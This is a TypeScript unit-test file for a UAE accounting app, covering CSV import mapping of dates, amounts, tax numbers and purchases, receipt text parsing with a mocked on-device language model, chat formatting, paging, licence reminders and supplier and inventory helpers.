	assert.deepEqual(read(['11/05/2026 10:30', '11-25-26']), { proven: 'MDY', sample: '11-25-26', dates: ['2026-11-05', '2026-11-25'] });
	// Nothing read before the answer.
	assert.deepEqual(read(['05/11/2026', '5/5/2026', '2026-11-25']), { proven: null, sample: '05/11/2026', dates: ['05/11/2026', '2026-05-05', '2026-11-25'] });
	assert.equal(mapExpense(['05/11/2026'], { date: 0 }, 'MDY').date, '2026-05-11');
	const mixed = read(['25/11/2026', '11/25/2026', '05/11/2026']);
	assert.deepEqual([mixed.proven, mixed.sample], [null, '05/11/2026'], 'dates that contradict each other prove nothing');
	assert.deepEqual(dateOrder(['25/11/2026', '11/25/2026']), { proven: null, sample: '25/11/2026' });
	// A mistyped 31 February is no day either way: it proves nothing, and the other date is asked about.
	assert.deepEqual(dateOrder(['04/03/2026', '02/31/2026']), { proven: null, sample: '04/03/2026' });
	assert.deepEqual(dateOrder(['04/03/2026', '31/02/2026', '02/31/2026']), { proven: null, sample: '04/03/2026' });
	assert.deepEqual(dateOrder(['04/03/2026', '02/31/2026', '28/02/2026']), { proven: 'DMY', sample: '28/02/2026' });
	assert.deepEqual(dateOrder(['02/31/2026']), { proven: null, sample: '' }, 'refused on its own row');
	assert.deepEqual(dateOrder(['2026-11-05', '05/05/2026', '46000', '', 'total']), { proven: null, sample: '' }, 'no doubt');
});

test('a payroll register is read in the order its own dates prove', () => {
	// The 16th is no month, so the leaver's first day is 1 November, not 11 January.
	const rows = [['Ravi', '01/11/2026', '16/11/2026'], ['Lena', '05/11/2026', '30/11/2026']].map((cells, i) => ({ line: i + 2, cells }));
	const map = { name: 0, start: 1, end: 2, joining_date: -1 };
	const order = dateOrder(columnCells(rows, [map.start, map.end, map.joining_date]));
	assert.deepEqual(order, { proven: 'DMY', sample: '16/11/2026' });
	assert.deepEqual(rows.map((r) => mapPayroll(r.cells, map, order.proven ?? '')).map((r) => [r.start, r.end]), [['2026-11-01', '2026-11-16'], ['2026-11-05', '2026-11-30']]);
	assert.equal(mapPayroll(['Ravi', '01/11/2026'], map, '').start, '01/11/2026', 'not read before the answer');
});

test('purchase CSV maps the customs base independently of supplier cost', () => {
	const map = autoMap(['date','supplier_name','supplier_country','net_amount','vat_amount','treatment','customs','import_value','permit_no','supply_date'], 'expenses');
	const row = mapExpense(['2026-04-02','Parts Ltd','CN','400','45','import_goods','reverse_charge','900','101-26-1234567','31/03/2026'], map, 'DMY');
	assert.deepEqual([row.net_amount, row.import_value, row.vat_amount], ['400.00', '900.00', '45.00']);
	assert.deepEqual([row.supplier_country, row.treatment, row.customs, row.permit_no, row.supply_date], ['CN', 'import_goods', 'reverse_charge', '101-26-1234567', '2026-03-31']);
	const payable = mapExpense(['400','45','900','import_goods','reverse_charge'], { total: 0, vat: 1, import_value: 2, treatment: 3, customs: 4 }, 'DMY');
	assert.equal(payable.net_amount, '400.00');
	const missing = mapExpense(['400','400','reverse_charge'], { total: 0, net: 1, treatment: 2 }, 'DMY');
	assert.equal(missing.vat_amount, '');
});

test('a purchase without VAT or recovery is worked out as the form does, by the table the server is tested on', () => {
	const cases = JSON.parse(readFileSync(new URL('../../../backend/tests/fixtures/purchase_vat.json', import.meta.url), 'utf8')) as Record<string, string>[];
	assert.ok(cases.length > 15);
	for (const c of cases) {
		const vat = suggestVat(c.net!, c.treatment!, c.customs, c.currency, c.import_value);
		assert.ok(calculate.equalDecimals(vat, c.vat), `${c.case}: ${vat}`);
		assert.equal(BLOCKED_CATEGORIES.includes((c.category ?? 'other') as never) ? '0' : '100', c.recoverable, c.case);
	}
});

test('a foreign purchase keeps its rate and its reverse charge on import; without a rate it is left to the server', () => {
	const head = ['date', 'supplier_name', 'currency', 'net_amount', 'vat_amount', 'treatment', 'recoverable_percent', 'exchange_rate'];
	const map = autoMap(head, 'expenses');
	const row = (cells: string[]) => mapExpense(cells, map, 'YMD');
	// USD 200 at 3.70 is AED 740.00; the 5% of USD 100.09 at 3.6725 is AED 18.38, of a rounded USD 5.00 only 18.36.
	const plain = row(['2026-12-01', 'Cloud Inc', 'USD', '200', '0', 'out_of_scope', '100', '3.7']);
	assert.deepEqual([plain.currency, plain.exchange_rate, plain.net_amount], ['USD', '3.7', '200.00']);
	const reverse = row(['2026-12-01', 'Cloud Inc', 'usd', '100.09', '5.0045', 'reverse_charge', '100', '٣٫٦٧٢٥']);
	assert.deepEqual([reverse.vat_amount, reverse.exchange_rate], ['5.0045', '3.6725']);
	const none = row(['2026-12-01', 'Cloud Inc', 'USD', '200', '', 'standard', '', '']);
	assert.deepEqual([none.exchange_rate, none.vat_amount, none.recoverable_percent], [undefined, '', '']);
	assert.equal(row(['2026-12-01', 'Cloud Inc', 'USD', '200', '0', 'zero', '', 'spot']).exchange_rate, '#VALUE!');
	assert.equal(row(['2026-12-01', 'Shop', 'AED', '200', '0', 'zero', '', '1']).exchange_rate, undefined);
});

test('digits of every script are read alike, and a cell without a number is an error of its row', () => {
	for (const trn of ['١٠٠٢٢٢٣٣٣٤٠٠٠٠٣', '۱۰۰۲۲۲۳۳۳۴۰۰۰۰۳', '१००२२२३३३४००००३', '１００２２２３３３４００００３', '100-2223-3340-0003']) {
		assert.equal(mapCustomer([trn], { trn: 0 }).trn, '100222333400003', trn);
		assert.equal(mapExpense([trn], { supplier_trn: 0 }, 'DMY').supplier_trn, '100222333400003', trn);
		assert.equal(mapOpening([trn], { trn: 0 }, 'DMY').trn, '100222333400003', trn);
		assert.equal(mapPayroll([trn], { person_id: 0 }, 'DMY').person_id, '100222333400003', trn);
	}
	assert.equal(mapCustomer(['applied for'], { trn: 0 }).trn, '#VALUE!');
	assert.equal(mapCustomer([''], { trn: 0 }).trn, undefined);
	assert.equal(mapCustomer(['+٩٧١ ٥٠ ١٢٣ ٤٥٦٧'], { phone: 0 }).phone, '+971501234567');
	assert.equal(normDate('٠٥/١٢/٢٠٢٦', 'DMY'), '2026-12-05');
	assert.equal(normDecimal('१,२३४.५०'), '1234.50');
	assert.equal(mapOpening(['३.६७२५'], { rate: 0 }, 'DMY').rate, '3.6725');
	assert.equal(mapOpening(['spot'], { rate: 0 }, 'DMY').rate, '#VALUE!');
});

test('the bell says what the provider gave without its XML, and that a fetch failed', () => {
	assert.equal(fetchNotice(null, '2026-12-28', '/x', 'Open'), null);
	const failed = fetchNotice({ error: 'asp_error' }, '2026-12-28', '/x', 'Open')!;
	assert.deepEqual([failed.code, failed.tone], ['einvoice_in_failed', 'danger']);
	const left = fetchNotice({ incomplete: 2 }, '2026-12-28', '/x', 'Open')!;
	assert.deepEqual([left.code, left.n], ['einvoice_in_incomplete', 2]);
	assert.notEqual(left.key, fetchNotice({ incomplete: 3 }, '2026-12-28', '/x', 'Open')!.key, 'another one shows again');
});

test('a tax number abroad is kept as typed, a dash is an empty cell and a wrong UAE number an error', () => {
	const csv = parseCsv(`Display Name,Company Name,Tax Registration Number,Billing Country
Noor,Noor LLC,100222333400003,United Arab Emirates
Dash,Dash LLC,-,United Arab Emirates
NA,NA LLC,N/A,United Arab Emirates
None,None LLC,none,
Berlin,Berlin GmbH,DE811234567,Germany
Riyadh,Riyadh Co,300055184400003,Saudi Arabia
Paris,Paris SARL,100222333500003,France
Vienna,Vienna GmbH,DE 811 234 567,
Old,Old LLC,1002223334,United Arab Emirates
Text,Text LLC,DE811234567,United Arab Emirates`);
	const map = autoMap(csv.headers, 'customers');
	assert.deepEqual(csv.rows.map((r) => mapCustomer(r.cells, map)).map((c) => [c.trn, c.foreign_tax_id, c.address.country]), [
		['100222333400003', undefined, 'AE'],
		[undefined, undefined, 'AE'],
		[undefined, undefined, 'AE'],
		[undefined, undefined, 'AE'],
		[undefined, 'DE811234567', 'DE'],
		[undefined, '300055184400003', 'SA'],
		['100222333500003', undefined, 'FR'], // a business abroad registered here as well
		[undefined, 'DE 811 234 567', 'DE'],
		['1002223334', undefined, 'AE'],
		['811234567', undefined, 'AE']
	]);
	// As the customers export writes them: the names a customer is screened by, and the number of its own country.
	const own = parseCsv(`name,legal_name,kind,trn,country,legal_name_ar,foreign_tax_id,tin
Client 52,Nobody Else LLC,business,,AE,مجموعة زورباك كيليمان,,
Pearl,Pearl GmbH,business,100222333500003,DE,,DE811234567,
Oasis,Oasis LLC,business,100999999900003,AE,,,1001111111`);
	const back = autoMap(own.headers, 'customers');
	assert.deepEqual(own.rows.map((r) => mapCustomer(r.cells, back)).map((c) => [c.legal_name_ar, c.trn, c.foreign_tax_id, c.tin]), [
		['مجموعة زورباك كيليمان', undefined, undefined, undefined],
		[undefined, '100222333500003', 'DE811234567', undefined],
		[undefined, '100999999900003', undefined, '1001111111'] // a member of a VAT group: its own TIN beside the group's TRN
	]);
	const bought = (supplier_trn: string, country = '') => {
		const e = mapExpense(['2026-12-01', 'X', supplier_trn, country, '100'], { date: 0, supplier_name: 1, supplier_trn: 2, supplier_country: 3, net: 4 }, 'YMD');
		return [e.supplier_trn, e.supplier_country];
	};
	assert.deepEqual(bought('LU26888617'), [undefined, 'LU']);
	assert.deepEqual(bought('26888617', 'Luxembourg'), [undefined, 'LU']);
	assert.deepEqual(bought('-'), [undefined, 'AE']);
	assert.deepEqual(bought('100222333400003', 'AE'), ['100222333400003', 'AE']);
	assert.deepEqual(bought('TRN 1002223334'), ['1002223334', 'AE'], 'refused on its row');
});

test('a purchase file keeps what is owed, what was paid and the category', () => {
	// As the purchases export writes them: an unpaid bill, a client dinner paid when bought, a bill paid in part.
	const csv = parseCsv(`date,supplier_name,document_number,description,category,treatment,currency,net_amount,vat_amount,recoverable_percent,due_date,paid,paid_at
2026-12-18,Gulf Paper,B-1,Paper,office,standard,AED,400,20,100,2027-01-17,0,
2026-12-10,Bistro,B-2,Client dinner,entertainment,standard,AED,300,15,0,,315,2026-12-10
2026-12-05,Desert Ink,B-3,Ink,cost_of_sales,standard,AED,200,10,100,2027-01-04,60,2026-12-20
2026-12-06,Desert Ink,B-4,Deposit,supplier_advance,out_of_scope,AED,500,0,100,,500,2026-12-06`);
	const said = (e: ReturnType<typeof mapExpense>) => [e.category, e.due_date, e.paid, e.open, e.paid_at, e.owed];
	const map = autoMap(csv.headers, 'expenses');
	assert.ok(csv.rows.every((r) => !paidUnsaid(r.cells, map)), 'nothing to ask');
	// The payment itself is worked out by the server, with the document's total.
	assert.deepEqual(csv.rows.map((r) => said(mapExpense(r.cells, map, ''))), [
		['office', '2027-01-17', '0.00', undefined, undefined, undefined],
		['entertainment', undefined, '315.00', undefined, '2026-12-10', undefined],
		['cost_of_sales', '2027-01-04', '60.00', undefined, '2026-12-20', undefined],
		['supplier_advance', undefined, '500.00', undefined, '2026-12-06', undefined]
	]);
	// The rest of what the export says: the rate and means of the payment, what an advance settled, and the days that place the VAT.
	const more = parseCsv(`date,currency,net_amount,vat_amount,treatment,due_date,paid,paid_at,paid_rate,payment_method,applied,received_on,vat_date,attribution,intended_payment_method,paid_in_cash
2026-03-30,EUR,1000,0,out_of_scope,2026-04-30,1000,2026-04-20,4.100001,cheque,,2026-04-02,,taxable,,
2026-03-30,AED,1000,50,standard,2026-04-30,0,,,mixed,500,,2026-07-01,residual,cash,
2026-03-30,AED,1000,50,standard,,1050,2026-03-30,,Visa 1234,,,,,,true`);
	const all = autoMap(more.headers, 'expenses');
	assert.deepEqual(more.rows.map((r) => mapExpense(r.cells, all, '')).map((e) => [e.paid_rate, e.payment_method, e.applied, e.received_on, e.vat_date, e.attribution, e.intended_payment_method, e.paid_in_cash]), [
		['4.100001', 'cheque', undefined, '2026-04-02', undefined, 'taxable', undefined, undefined],
		[undefined, 'mixed', '500.00', undefined, '2026-07-01', 'residual', 'cash', undefined],
		[undefined, undefined, undefined, undefined, undefined, undefined, undefined, true]
	]);
	// Another app's bills: what is left of the total, and one that says nothing.
	const bills = parseCsv(`Bill Date,Due Date,Vendor Name,Category,SubTotal,Tax Amount,Total,Balance
2026-11-01,2026-12-01,A,Cost of sales,100,5,105,0
2026-11-02,,B,Something else,100,5,105,105
2026-11-03,,C,,100,5,105,45.50
2026-11-04,,D,,100,5,105,0
2026-11-05,,E,,100,5,105,-
2026-11-06,2026-12-06,F,,100,5,105,open`);
	const m = autoMap(bills.headers, 'expenses');
	assert.deepEqual(bills.rows.map((r) => paidUnsaid(r.cells, m)), [false, false, false, false, true, false]);
	const read = (owed: boolean) => bills.rows.map((r) => said(mapExpense(r.cells, m, '', owed)));
	assert.deepEqual(read(false), [
		['cost_of_sales', '2026-12-01', undefined, '0.00', undefined, undefined],
		['other', undefined, undefined, '105.00', undefined, undefined],
		['other', undefined, undefined, '45.50', undefined, undefined],
		['other', undefined, undefined, '0.00', undefined, undefined],
		['other', undefined, undefined, undefined, undefined, false],
		['other', '2026-12-06', undefined, '#VALUE!', undefined, undefined]
	]);
	assert.deepEqual(read(true)[4], ['other', undefined, undefined, undefined, undefined, true], 'still owed, as the person said');
	assert.ok(paidUnsaid(['2026-11-05', '100'], { date: 0, net: 1 }));
});

test('row mapping: customers and expenses', () => {
	const c = mapCustomer(['Oasis', 'Oasis LLC', 'AP@OASIS.AE', 'Dubai', 'U.A.E', '100-765-432-100-003'], {
		name: 0, legal_name: 1, email: 2, city: 3, country: 4, trn: 5, phone: -1, street: -1, region: -1, postal_code: -1
	});
	assert.equal(c.kind, 'business');
	assert.equal(c.email, 'ap@oasis.ae');
	assert.equal(c.trn, '100765432100003');
	assert.deepEqual([c.address.country, c.address.emirate], ['AE', 'DXB']);
	// This app's own file: the emirate has a column of its own, and a city need not say it.
	const own = 'name,legal_name,kind,trn,email,phone,street,city,emirate,region,country,postal_code,designated_zone'.split(',');
	const back = autoMap(own, 'customers');
	const read = (line: string) => {
		const x = mapCustomer(line.split(','), back);
		return [x.kind, x.address.city, x.address.emirate, x.address.region, x.designated_zone];
	};
	assert.deepEqual(read('Al Ain Farms,Al Ain Farms LLC,business,,,,Souq St,Al Ain,AUH,,AE,,'), ['business', 'Al Ain', 'AUH', undefined, undefined]);
	assert.deepEqual(read('JAFZA Tools,JAFZA Tools FZE,business,,,,Gate 4,Jebel Ali,DXB,,AE,,Jebel Ali Free Zone'), ['business', 'Jebel Ali', 'DXB', undefined, 'Jebel Ali Free Zone']);
	assert.deepEqual(read('Hudson Co,Hudson Co Inc,business,,,,1 Main,Albany,,NY,US,12207,'), ['business', 'Albany', undefined, 'NY', undefined]);
	assert.deepEqual(read('Mona Saleh,Mona Saleh,individual,,,,Marina,Dubai,DXB,,AE,,'), ['individual', 'Dubai', 'DXB', undefined, undefined]);
	// Another app's one column for either.
	const other = autoMap(['Customer Name', 'City', 'Emirate', 'Country'], 'customers');
	const abroad = mapCustomer(['Hudson Co', 'Albany', 'New York', 'US'], other).address;
	assert.deepEqual([mapCustomer(['Farms', 'Al Ain', 'Abu Dhabi', 'AE'], other).address.emirate, abroad.region], ['AUH', 'New York']);
	const e = mapExpense(['05/11/2026', 'DEWA', '1,050.00', '1,000'], { date: 0, supplier_name: 1, total: 2, net: 3, vat: -1, supplier_trn: -1, document_number: -1, description: -1, currency: -1 }, 'DMY');
	assert.deepEqual([e.date, e.net_amount, e.vat_amount, e.treatment, e.description], ['2026-11-05', '1000.00', '50.00', 'standard', 'DEWA']);
	const zero = mapExpense(['2026-11-05', 'Bank', '25'], { date: 0, supplier_name: 1, net: 2, vat: -1, total: -1, supplier_trn: -1, document_number: -1, description: -1, currency: -1 }, 'DMY');
	assert.deepEqual([zero.vat_amount, zero.treatment], ['0.00', 'out_of_scope']);
});

test('CSV amounts preserve scientific notation and reject partial numbers', () => {
	assert.equal(normDecimal('1.2E+4'), '12000.00');
	assert.equal(normDecimal('1.25e-1'), '0.13');
	assert.equal(normDecimal('-1.25E-1'), '-0.13');
	assert.equal(normDecimal('9007199254740993e-2'), '90071992547409.93');
	assert.equal(normDecimal('١٫٢E+٤'), '12000.00');
	assert.equal(normDecimal('١٢٬٣٤٥٫٦٧'), '12345.67');
	assert.equal(normDecimal('AED 1.2e4'), '12000.00');
	assert.equal(normDecimal('1,2E4'), '12000.00');
	for (const bad of ['1.2E+', '1.2e+4000000', '1e2e3', '3 units 4', '10-20', '12,3,4', '(12.50', '1.23.45']) {
		assert.equal(normDecimal(bad), null, bad);
	}
	assert.equal(mapPayroll(['1.2E+4'], { basic: 0 }, 'DMY').basic, '12000.00');
	assert.equal(mapExpense(['1.2e4'], { net: 0 }, 'DMY').net_amount, '12000.00');
	assert.equal(mapExpense(['1.2e', '12'], { net: 0, total: 1 }, 'DMY').net_amount, '#VALUE!');
	assert.equal(mapOpening(['1e+', '500'], { open: 0, total: 1 }, 'DMY').open, '#VALUE!');
	assert.equal(mapExpense(['12', '1e+'], { net: 0, vat: 1 }, 'DMY').vat_amount, '#VALUE!');
	assert.equal(mapExpense(['12', '2units'], { net: 0, total: 1 }, 'DMY').net_amount, '#VALUE!');
	assert.equal(mapPayroll(['1.2E+'], { basic: 0 }, 'DMY').basic, '#VALUE!');
	assert.equal(mapOpening(['12', '1.2E+'], { open: 0, total: 1 }, 'DMY').total, '#VALUE!');
});

test('purchases keep credit and debit notes distinct from bills', () => {
	const map = autoMap(['Supplier', 'Document Type', 'Original document', 'Net'], 'expenses');
	const mapRow = (kind: string) => mapExpense(['Atlas', kind, 'B-10', '100'], map, 'DMY');
	assert.equal(mapRow('Bill').credit_note, false);
	assert.equal(mapRow('Credit Note').credit_note, true);
	assert.equal(mapRow('TRUE').credit_note, true);
	assert.equal(mapRow('Credit Note').original_document, 'B-10');
	assert.equal(mapRow('Debit Note').debit_note, true);
	assert.equal(mapRow('Unrecognised').credit_note, '#VALUE!', 'blank or null fields are dropped when importing');
});

// --- On-device receipt parsing -----------------------------------------------------------------
import { amountsIn, datesIn, parseReceiptText, statedPages, toSuggestion, trnsIn } from './receipts/parse.ts';

const TODAY = '2026-12-10';

test('receipt: UAE utility tax invoice', () => {
	const r = parseReceiptText(
		`DUBAI ELECTRICITY & WATER
TAX INVOICE No. DEWA-2026-10-555
TRN 100111222333003
Date: 2026-10-05
Electricity October 2026
Net amount AED 1,000.00
VAT 5% AED 50.00
Total AED 1,050.00`,
		TODAY
	);
	assert.equal(r.supplier_name, 'DUBAI ELECTRICITY & WATER');
	assert.equal(r.supplier_trn, '100111222333003');
	assert.equal(r.document_number, 'DEWA-2026-10-555');
	assert.equal(r.date, '2026-10-05');
	assert.deepEqual([r.net_amount, r.vat_amount, r.total_amount], ['1000.00', '50.00', '1050.00']);
	assert.equal(r.treatment, 'standard');
	assert.equal(r.category, 'utilities');
	assert.equal(r.confidence, 'high');
	assert.deepEqual(r.issues, []);
});

test('receipt: restaurant, day-first date, blocked input tax', () => {
	const r = parseReceiptText(
		`SHAKE SHACK DUBAI MALL
Tel: +971 4 123 4567
TRN: 100 2345 6789 0003
Simplified Tax Invoice
Receipt #: 4471
Date: 12/11/2026 19:42
2 x ShackBurger 70.00
1 x Fries 18.00
Subtotal 83.81
VAT 5% 4.19
Total AED 88.00`,
		TODAY
	);
	assert.equal(r.supplier_trn, '100234567890003');
	assert.equal(r.date, '2026-11-12', 'UAE receipts are day-first');
	assert.equal(r.document_number, '4471');
	assert.deepEqual([r.net_amount, r.vat_amount, r.total_amount], ['83.81', '4.19', '88.00']);
	assert.equal(r.category, 'entertainment');
	assert.equal(toSuggestion(r).suggestion.recoverable_percent, '0');
	// A staff benefit read on the device is blocked by default too (Executive Regulation Art. 53(1)(c)).
	assert.equal(toSuggestion({ category: 'employee_benefits' }).suggestion.recoverable_percent, '0');
});

test('a reverse-charge notice never reduces what the employee paid', () => {
	const document = parseReceiptText('London Consulting\nTotal Amount Due USD 100.10\nVAT reverse charge applies', TODAY);
	const suggested = toSuggestion(document).suggestion;
	assert.equal(suggested.treatment, 'reverse_charge');
	assert.equal(fromScan(suggested).amount, '100.10');
	assert.equal(suggested.vat_amount, '5.005');
});

test('receipt: foreign SaaS invoice becomes a reverse-charge suggestion', () => {
	const r = parseReceiptText(
		`Amazon Web Services EMEA SARL
Invoice Number: EUINAE26-123456
Invoice Date: November 2, 2026
Total Amount Due USD 120.50`,
		TODAY
	);
	assert.equal(r.currency, 'USD');
	assert.equal(r.treatment, 'reverse_charge');
	assert.equal(r.vat_amount, '6.025', 'retain self-assessed 5% until conversion');
	assert.equal(toSuggestion(r).suggestion.vat_amount, '6.025');
	const scanned = toSuggestion({ currency: 'USD', treatment: 'reverse_charge', total_amount: '100.10', vat_amount: '0' });
	assert.equal(scanned.suggestion.net_amount, '100.10');
	assert.equal(scanned.suggestion.vat_amount, '5.005');
	assert.equal(toSuggestion({ currency: 'USD', treatment: 'standard', net_amount: '100.10', vat_amount: '1' }).suggestion.vat_amount, '1.00');
	assert.equal(r.date, '2026-11-02');
	assert.equal(r.category, 'software');
	assert.ok(r.issues.includes('reverse_charge_guess'));
});

test('receipt: Arabic digits and labels, OCR-damaged TRN, buyer TRN ignored', () => {
	assert.equal(normalizeDigits('١٬٠٥٠٫٠٠'), '1,050.00');
	assert.equal(normDecimal('－１，２３４．５０'), '-1234.50');
	assert.equal(normDecimal('１２３。４５'), null, 'an unknown mark is never dropped');
	assert.deepEqual(trnsIn('TRN: 1OO111222333OO3'), ['100111222333003']);
	const r = parseReceiptText(
		`مؤسسة النخيل للتجارة
Customer TRN 100765432100003
الرقم الضريبي ١٠٠١١١٢٢٢٣٣٣٠٠٣
التاريخ ٠٥/١٠/٢٠٢٦
المجموع الفرعي ٢٠٠٫٠٠
ضريبة القيمة المضافة ١٠٫٠٠
الإجمالي ٢١٠٫٠٠ درهم`,
		TODAY
	);
	assert.equal(r.supplier_trn, '100111222333003');
	assert.equal(r.date, '2026-10-05');
	assert.deepEqual([r.net_amount, r.vat_amount, r.total_amount], ['200.00', '10.00', '210.00']);
	assert.equal(r.currency, 'AED');
});

test('receipt: only a VAT-inclusive total → net and VAT derived at 5%', () => {
	const r = parseReceiptText(`ENOC Station 1043\nTRN 100333444555003\n15-Oct-2026\nSuper 98 40.12 L\nTOTAL AED 105.00\nIncl. VAT`, TODAY);
	assert.deepEqual([r.net_amount, r.vat_amount, r.total_amount], ['100.00', '5.00', '105.00']);
	assert.equal(r.date, '2026-10-15');
	assert.equal(r.category, 'travel');
	assert.ok(r.issues.includes('vat_derived'));
});

test('receipt helpers: amounts, dates, garbage', () => {
	assert.deepEqual(amountsIn('VAT 5% 4.19').map(String), ['419']);
	assert.deepEqual(amountsIn('Total AED 1,050').map(String), ['105000']);
	assert.deepEqual(amountsIn('Qty 3 x 12.5%'), []);
	assert.deepEqual(datesIn('Due 31/02/2026 Bill 28/02/2026', TODAY), ['2026-02-28'], '31 Feb is rejected');
	assert.deepEqual(datesIn('01/01/2031', TODAY), [], 'future receipts are rejected');
	const junk = parseReceiptText('~~ ## ..', TODAY);
	assert.equal(junk.confidence, 'low');
	assert.ok(junk.issues.includes('unreadable'));
	assert.deepEqual(toSuggestion({ supplier_trn: '123', net_amount: '1,000.5', date: '2026-13-40' }).suggestion, { net_amount: '1000.50' });
});

import { merge, readWithNano } from './receipts/reader.ts';

test('receipt: Chrome built-in model is used only when already available, and validated', async () => {
	const rules = parseReceiptText('SOME SHOP\nTotal 105.00', TODAY);
	const g = globalThis as { LanguageModel?: unknown };
	g.LanguageModel = { availability: async () => 'downloadable', create: async () => assert.fail('must not download') };
	assert.equal(await readWithNano(new Blob(['x'], { type: 'image/png' }), 'x'), null);
	let prompted: unknown = null;
	g.LanguageModel = {
		availability: async () => 'available',
		create: async () => ({
			prompt: async (input: unknown, opts: { responseConstraint: object }) => {
				prompted = { input, opts };
				return JSON.stringify({ supplier_name: 'Some Shop LLC', supplier_trn: '100111222333003', document_number: '', date: '2026-11-30', description: 'Stationery', currency: 'AED', net_amount: '100.00', vat_amount: '5.00', total_amount: '105.00', category: 'office' });
			},
			destroy() {}
		})
	};
	const model = await readWithNano(new Blob(['x'], { type: 'image/png' }), 'x');
	assert.ok(prompted, 'prompted with image + schema');
	assert.equal(model?.document_number, undefined, 'empty strings dropped');
	const merged = merge(rules, model);
	assert.equal(merged.supplier_trn, '100111222333003');
	assert.deepEqual([merged.net_amount, merged.vat_amount, merged.total_amount], ['100.00', '5.00', '105.00']);
	assert.ok(!merged.issues.includes('vat_derived'));
	// A model answer that does not add up never overrides the amounts.
	const bad = merge(rules, { net_amount: '90.00', vat_amount: '5.00', total_amount: '105.00', supplier_trn: '123' });
	assert.equal(bad.net_amount, rules.net_amount);
	assert.equal(bad.supplier_trn, rules.supplier_trn);
	delete g.LanguageModel;
});

import { formatMessage, speakable } from './chat.ts';

test('chat: bold and line breaks without HTML', () => {
	assert.deepEqual(formatMessage('Total **AED 1,050.00** due\nok'), [
		[{ text: 'Total ', bold: false }, { text: 'AED 1,050.00', bold: true }, { text: ' due', bold: false }],
		[{ text: 'ok', bold: false }]
	]);
	assert.deepEqual(formatMessage('<b>x</b> **unclosed'), [[{ text: '<b>x</b> **unclosed', bold: false }]]);
	assert.deepEqual(formatMessage(''), [[]]);
});

import { pageWindow, paginate } from './paging.ts';

test('paging: clamping, bounds and compact window', () => {
	assert.deepEqual(paginate(100, 1, 10), { page: 1, pages: 10, start: 0, end: 10 });
	assert.deepEqual(paginate(100, 99, 25), { page: 4, pages: 4, start: 75, end: 100 });
	assert.deepEqual(paginate(0, 3, 10), { page: 1, pages: 1, start: 0, end: 0 });
	assert.deepEqual(paginate(23, 3, 10), { page: 3, pages: 3, start: 20, end: 23 });
	assert.deepEqual(pageWindow(1, 10), [1, 2, null, 10]);
	assert.deepEqual(pageWindow(5, 10), [1, null, 4, 5, 6, null, 10]);
	assert.deepEqual(pageWindow(2, 3), [1, 2, 3]);
	assert.deepEqual(pageWindow(1, 1), [1]);
});

test('licence reminder: from 3 months before expiry, stages for re-showing, gone once renewed', () => {
	assert.equal(addMonths('2026-11-30', 3), '2027-02-28');
	assert.equal(addMonths('2026-12-10', 3), '2027-03-10');
	const today = '2026-12-10';
	assert.equal(licenceNotice(undefined, today), null);
	assert.equal(licenceNotice('2027-03-11', today), null, 'more than 3 months away');
	assert.equal(licenceNotice('2028-01-01', today), null, 'renewed');
	assert.deepEqual(
		[licenceNotice('2027-03-10', today)?.key, licenceNotice('2027-01-10', today)?.key, licenceNotice('2026-12-10', today)?.code],
		['licence:2027-03-10:3m', 'licence:2027-01-10:1m', 'licence_expiry']
	);
	const late = licenceNotice('2026-12-09', today, '/x');
	assert.equal(late?.code, 'licence_expired');
	assert.equal(late?.tone, 'danger');
	assert.equal(late?.href, '/x');
});

test('suppliers: a bill\'s payee is its linked profile; otherwise the profiles that fit it (TRN, else name)', () => {
	const p = (id: string, name: string, trn: string | null) => ({ id, name, trn, email: null, country: 'AE', iban: null, bic: null });
	const all = [p('a', 'Alpha Paper', '100444555600003'), p('b', 'Alpha Paper', '100444555800003'), p('c', 'Beta', null)];
	const bill = (supplier_id: string | null, supplier_trn: string | null = null) => ({ supplier_name: ' alpha paper ', supplier_trn, supplier_id });
	assert.deepEqual(payeeOf(all, bill('a')), { linked: true, dangling: false, fits: [] });
	assert.deepEqual(payeeOf(all, bill(null)).fits.map((x) => x.id), ['a', 'b'], 'no TRN on the bill: by name');
	assert.deepEqual(payeeOf(all, bill(null, '100444555800003')).fits.map((x) => x.id), ['b'], 'both have one: by TRN');
	const gone = payeeOf(all, bill('deleted'));
	assert.deepEqual([gone.linked, gone.dangling, gone.fits.length], [false, true, 2]);
	// Names compare as the server folds them: Unicode forms, invisible characters and spaces aside.
	const cafe = [p('n', 'Caf\u00e9 Supplies', '100444555600003'), p('d', 'Cafe\u0301  Supplies', '100444555800003'), p('z', 'Caf\u00e9\u200b Supplies', null)];
	for (const name of ['caf\u00e9 supplies', 'CAFE\u0301 SUPPLIES', 'Caf\u00e9\u00a0Supplies\u200b', '\ufeffCaf\u00e9\u2003Supplies ']) {
		assert.deepEqual(payeeOf(cafe, { supplier_name: name, supplier_id: null }).fits.map((x) => x.id), ['n', 'd', 'z'], name);
	}
	assert.equal(fold('\uff21\uff23\uff2d\u00ad  Ltd'), 'acm ltd', 'full-width letters, soft hyphen');
});

test('supplier checks: what a check achieves, as verification.rs counts it (FTA Decision 13/2026 Art. 3)', () => {
	const c: SupplierCheck = {
		performed_on: '2026-10-01', person: 'legal', incorporation: true, identity_document: true, met: false, premises: 'visit', premises_fit: true,
		risk_address: false, risk_staff: false, risk_volume: false, bank_confirmation: false, public_review: false
	};
	assert.equal(checkLevel(c), 'standard');
	assert.equal(checkLevel({ ...c, risk_staff: true }), 'none', 'an indicator without its explanation');
	assert.equal(checkLevel({ ...c, risk_staff: true, risk_explanation: ' ' }), 'none', 'a blank explanation is none');
	assert.equal(checkLevel({ ...c, risk_staff: true, risk_explanation: 'New owners', bank_confirmation: true, public_review: true }), 'enhanced');
	assert.equal(checkLevel({ ...c, person: 'natural' }), 'none', 'an individual must be met');
	assert.equal(checkLevel({ ...c, premises: null }), 'none', 'its place of business verified');
});

test('inventory: reorder suggestions grouped by supplier, unassigned last; low-stock notice per day', () => {
	const s = (name: string, supplier: Suggestion['supplier']): Suggestion => ({
		item_id: name, name, unit_code: 'H87', location_id: null, on_hand: '1', on_order: '0', level: '5', quantity: '5', unit_cost: '1', supplier
	});
	const groups = bySupplier([
		s('Toner', null),
		s('Paper', { name: 'Gulf Paper', country: 'AE' }),
		s('Pens', { name: 'Al Noor', trn: '100000000000003', country: 'AE' }),
		s('Envelopes', { name: 'gulf paper ', country: 'AE' })
	]);
	assert.deepEqual(groups.map((g) => [g.supplier?.name ?? '', g.lines.map((l) => l.name)]), [
		['Al Noor', ['Pens']],
		['Gulf Paper', ['Paper', 'Envelopes']],
		['', ['Toner']]
	]);
	assert.equal(locName([{ id: 'a', main: true, name: '', archived: false }], 'a', 'Main'), 'Main', 'the unnamed main location');
